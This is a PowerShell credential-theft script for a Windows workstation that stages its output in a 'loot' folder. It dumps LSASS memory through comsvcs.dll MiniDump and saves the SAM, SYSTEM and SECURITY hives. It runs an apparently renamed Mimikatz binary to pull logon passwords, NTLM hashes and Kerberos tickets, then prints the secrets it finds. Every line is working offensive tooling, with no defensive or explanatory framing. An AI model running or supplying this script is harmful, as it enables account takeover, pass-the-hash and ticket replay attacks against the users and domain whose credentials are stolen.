$ErrorActionPreference='Continue'
$M='C:\Temp\loot\ws02\mimi'
$p=(Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p "$M\lsass.dmp" full
"DMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
New-Item -ItemType Directory -Force "$M\hives" | Out-Null
reg save hklm\sam "$M\hives\SAM" /y | Out-Null
reg save hklm\system "$M\hives\SYSTEM" /y | Out-Null
reg save hklm\security "$M\hives\SECURITY" /y | Out-Null
"HIVES=" + ((Get-ChildItem "$M\hives" | Measure-Object).Count)
Copy-Item C:\Temp\mk.exe C:\Temp\mkx.exe -Force -EA 0
Start-Sleep 6
& C:\Temp\mkx.exe "privilege::debug" "sekurlsa::minidump C:\Temp\loot\ws02\mimi\lsass.dmp" "sekurlsa::logonpasswords" "exit" 2>&1 | Out-File -Encoding utf8 "$M\lg2.txt"
"LG2=" + (Get-Item "$M\lg2.txt").Length
& C:\Temp\mkx.exe "privilege::debug" "sekurlsa::minidump C:\Temp\loot\ws02\mimi\lsass.dmp" "sekurlsa::tickets /export" "exit" 2>&1 | Out-File -Encoding utf8 "$M\tk2.txt"
"TK2=" + (Get-Item "$M\tk2.txt").Length
"=== LOGON"; (Get-Content "$M\lg2.txt" | Select-String 'User Name|Domain|NTLM|Password|SHA1|DPAPI|Authentication Id') | % { $_.Line } | Select -First 120
"=== TK"; (Get-Content "$M\tk2.txt" | Select-String 'User|Domain|Server|Export') | % { $_.Line } | Select -First 40
"=== KIRBI"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
